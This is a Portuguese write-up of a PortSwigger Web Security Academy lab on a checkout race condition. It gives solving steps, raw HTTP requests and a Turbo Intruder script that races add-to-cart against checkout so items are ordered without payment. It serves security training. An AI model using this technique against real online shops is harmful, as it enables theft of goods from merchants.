# Lab 08 — Race Condition em Pagamentos

**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/race-conditions  
**Categoria:** Race Conditions

## Objetivo
Adicionar itens ao carrinho durante o processamento de checkout via paralelismo entre `POST /cart` e `POST /cart/checkout`, adquirindo produtos sem pagar por eles.

## Vulnerabilidade
O endpoint de checkout lê o conteúdo do carrinho e valida o saldo em momentos distintos durante o processamento. Se um item é adicionado ao carrinho após a leitura do conteúdo mas antes da finalização do pedido, o item pode ser incluído no pedido sem ter sido considerado na validação de saldo. Similarmente, se o checkout processa o pagamento antes de "fechar" o carrinho, itens adicionados durante o processamento podem ser incluídos gratuitamente.

## Passos para resolver
1. Faça login com `wiener:peter`. Configure o carrinho apenas com o item que você pode pagar.
2. Capture `POST /cart` (adicionar item) e `POST /cart/checkout` no Burp Proxy.
3. Crie um grupo no Repeater com as duas requisições.
4. Certifique-se que o carrinho está no estado correto (apenas item pagável) antes do ataque.
5. Envie o grupo em paralelo — `POST /cart` com o item caro + `POST /cart/checkout` simultaneamente.
6. Se o timing for correto, o pedido é confirmado incluindo o item adicionado durante o processamento.
7. Repita o ataque se necessário (race conditions são probabilísticas).

## Payload / Script

**Requisição A — adicionar item caro ao carrinho:**
```
POST /cart HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/x-www-form-urlencoded

productId=1&redir=PRODUCT&quantity=1
```

**Requisição B — finalizar checkout:**
```
POST /cart/checkout HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION-COOKIE
Content-Type: application/x-www-form-urlencoded

csrf=SEU-CSRF-TOKEN
```

**Turbo Intruder para múltiplas tentativas:**
```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        engine=Engine.BURP2
    )
    
    addToCartReq = '''POST /cart HTTP/2
Host: SEU-LAB-ID.web-security-academy.net
Cookie: session=SEU-SESSION
Content-Type: application/x-www-form-urlencoded
Content-Length: 36

productId=1&redir=PRODUCT&quantity=1'''
    
    engine.queue(addToCartReq, gate='race1')
    engine.queue(target.req, gate='race1')  # checkout request
    engine.openGate('race1')
```

## Por que funciona
O processamento de checkout em muitas aplicações segue estas etapas não atômicas:
1. Ler itens do carrinho
2. Calcular total
3. Verificar saldo do usuário
4. Processar pagamento
5. Criar registro do pedido com os itens do carrinho
6. Limpar o carrinho

A race window existe entre os passos 3-5: o saldo é verificado antes do carrinho ser "trancado". Se `POST /cart` adiciona um novo item entre os passos 3 e 5, o item aparece no registro do pedido (passo 5) sem ter sido incluído na verificação de saldo (passo 3). O single-packet attack maximiza a probabilidade de o timing ser acertado nessa janela específica.
